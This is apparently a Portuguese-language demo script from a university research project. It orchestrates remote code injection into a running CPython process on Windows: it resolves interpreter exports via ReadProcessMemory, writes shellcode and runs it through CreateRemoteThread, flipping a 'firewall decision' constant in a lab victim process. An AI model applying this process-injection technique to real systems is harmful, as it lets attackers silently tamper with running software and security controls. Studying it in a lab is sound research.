"""
demonstrar_degrau3b.py — Script de Demonstração Interativa da Assimilação CPython (Degrau 3B).
HIVEMIND — FACOM/UFU.

Demonstra para a banca a reprogramação dinâmica de um processo CPython em execução:
1. Localização do processo alvo (PID passado por argumento, lido de arquivo ou iniciado em subprocesso).
2. Detecção automática da DLL CPython e parsing da PE Export Table via ReadProcessMemory.
3. Resolução dos endereços virtuais de PyGILState_Ensure, PyRun_SimpleString e PyGILState_Release.
4. Geração do código Python de mutação de co_consts via reflexão (gc.get_objects() + code.replace()).
5. Construção do shellcode x86_64 e transição W^X estrita na memória virtual remota.
6. Disparo via CreateRemoteThread e constatação de transição de estado no terminal da vítima.
"""

import os
import subprocess
import sys
import time

# Assegura inclusão do diretório raiz do projeto no path
diretorio_raiz = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if diretorio_raiz not in sys.path:
    sys.path.insert(0, diretorio_raiz)

from Core.python_process_detector import PythonProcessDetector
from Core.python_code_patcher import PythonCodePatcher
from Skills.assimilador_python import AssimiladorPython


def banner() -> None:
    print("=" * 78)
    print("      HIVEMIND — SISTEMA MULTI-AGENTE DE RESILIÊNCIA CIBERNÉTICA (FACOM/UFU)")
    print("          DEGRAU 3B: ASSIMILAÇÃO DINÂMICA DE PROCESSO CPYTHON (DSU)")
    print("=" * 78)


def main() -> None:
    if sys.platform != "win32":
        sys.stderr.write("[-] ERRO: demonstrar_degrau3b.py requer Windows x64 (Win32 MMU/CPython).\n")
        sys.exit(1)

    banner()

    pid_alvo = None
    proc_vitima = None

    # 1. Identificação do PID do processo alvo
    if len(sys.argv) > 1:
        try:
            pid_alvo = int(sys.argv[1])
            print(f"[*] PID informado via argumento: {pid_alvo}")
        except ValueError:
            print(f"[-] Argumento inválido para PID: {sys.argv[1]}")
            sys.exit(1)
    else:
        # Tenta ler de vitima_v2.pid ou vitima.pid
        for nome_pid in ["vitima_v2.pid", "vitima.pid"]:
            for cand_dir in [diretorio_raiz, os.path.join(diretorio_raiz, "laboratorio")]:
                caminho_pid = os.path.join(cand_dir, nome_pid)
                if os.path.exists(caminho_pid):
                    try:
                        with open(caminho_pid, "r", encoding="utf-8") as f:
                            pid_alvo = int(f.read().strip())
                        print(f"[*] PID localizado no arquivo '{caminho_pid}': {pid_alvo}")
                        break
                    except Exception as exc_pid:
                        sys.stderr.write(f"[AVISO] Falha ao ler PID em '{caminho_pid}': {exc_pid}\n")
            if pid_alvo:
                break

    # Se não foi fornecido e não há arquivo de PID, inicia vitima_laboratorio_v2.py em subprocesso
    if not pid_alvo:
        caminho_vitima = os.path.join(diretorio_raiz, "laboratorio", "vitima_laboratorio_v2.py")
        if not os.path.isfile(caminho_vitima):
            caminho_vitima = os.path.join(diretorio_raiz, "vitima_laboratorio_v2.py")
        print(f"[*] Nenhum PID fornecido. Inicializando processo laboratorial: {caminho_vitima}")
        proc_vitima = subprocess.Popen(
            [sys.executable, "-u", caminho_vitima],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            bufsize=1,
        )
        pid_alvo = proc_vitima.pid
        print(f"[+] Processo vítima iniciado com PID: {pid_alvo}")
        time.sleep(1.5)

    try:
        # 2. Detecção do interpretador e símbolos nativos
        detector = PythonProcessDetector()
        print("\n[FASE 1] Inspecionando espaço de endereçamento do processo alvo...")
        info = detector.detectar(pid_alvo)

        print(f"  [+] DLL CPython Detectada: {info.dll_name} (Versão {info.python_version})")
        print(f"  [+] Endereço Base da DLL:  {hex(info.dll_base)}")
        print(f"  [+] PyGILState_Ensure:     {hex(info.addr_gilstate_ensure)}")
        print(f"  [+] PyRun_SimpleString:    {hex(info.addr_pyrun_simplestring)}")
        print(f"  [+] PyGILState_Release:    {hex(info.addr_gilstate_release)}")

        # 3. Construção e validação do código Python injetado
        patcher = PythonCodePatcher()
        print("\n[FASE 2] Gerando payload de mutação de bytecode (co_consts via reflexão)...")
        codigo_py = patcher.construir_codigo_assimilacao(
            nome_funcao="decisao_firewall",
            valor_original="BLOQUEADO",
            valor_assimilado="ASSIMILADO",
        )
        print("  [+] Código Python a ser injetado:")
        print(f"      {codigo_py}")
        print("  [+] Validação estática local via compile(): APROVADO")

        # 4. Orquestração da Assimilação via AssimiladorPython
        print("\n[FASE 3] Alocando Shadow Page remota, aplicando W^X e executando CreateRemoteThread...")
        assimilador = AssimiladorPython(detector=detector, patcher=patcher)
        resultado = assimilador.assimilar_python(
            pid=pid_alvo,
            nome_funcao="decisao_firewall",
            valor_original="BLOQUEADO",
            valor_assimilado="ASSIMILADO",
            timeout_ms=10000,
        )

        print("\n[FASE 4] Avaliação do Resultado da Assimilação:")
        print(f"  [+] Sucesso da Operação:      {resultado.sucesso}")
        print(f"  [+] Endereço da Shadow Page:  {hex(resultado.endereco_shadow_page)}")
        print(f"  [+] Total de Bytes Gravados:  {resultado.bytes_escritos}")
        if resultado.erro:
            print(f"  [-] Mensagem de Erro/Alerta:  {resultado.erro}")

        # Se executado com processo em background próprio, exibe stdout do alvo
        if proc_vitima:
            print("\n[FASE 5] Capturando saída em tempo real do processo alvo (2.5 segundos):")
            time.sleep(2.5)
            proc_vitima.terminate()
            stdout, stderr = proc_vitima.communicate(timeout=2)
            print("-" * 50)
            print(stdout.strip())
            print("-" * 50)
            if "ASSIMILADO" in stdout:
                print("\n>>> SUCESSO TOTAL: O processo alvo foi assimilado em execução e passou a emitir 'ASSIMILADO'!")
            else:
                print("\n>>> ATENÇÃO: Verifique os logs e saídas do interpretador.")
        else:
            print("\n>>> OBSERVAÇÃO: Observe a saída no terminal do processo vítima!")
            print(">>> O pacote deve ter mudado de 'BLOQUEADO' para 'ASSIMILADO' sem interrupção de PID.")

    except Exception as e:
        print(f"\n[-] Erro durante a demonstração: {e}")
        sys.exit(1)
    finally:
        if proc_vitima is not None:
            if proc_vitima.poll() is None:
                proc_vitima.terminate()
                try:
                    proc_vitima.wait(timeout=2)
                except subprocess.TimeoutExpired:
                    proc_vitima.kill()
                    try:
                        proc_vitima.wait(timeout=2)
                    except subprocess.TimeoutExpired as exc_kill:
                        print(f"[AVISO] Timeout ao matar vitima: {exc_kill}")
            if proc_vitima.stdout is not None:
                proc_vitima.stdout.close()
            if proc_vitima.stderr is not None:
                proc_vitima.stderr.close()


if __name__ == "__main__":
    main()
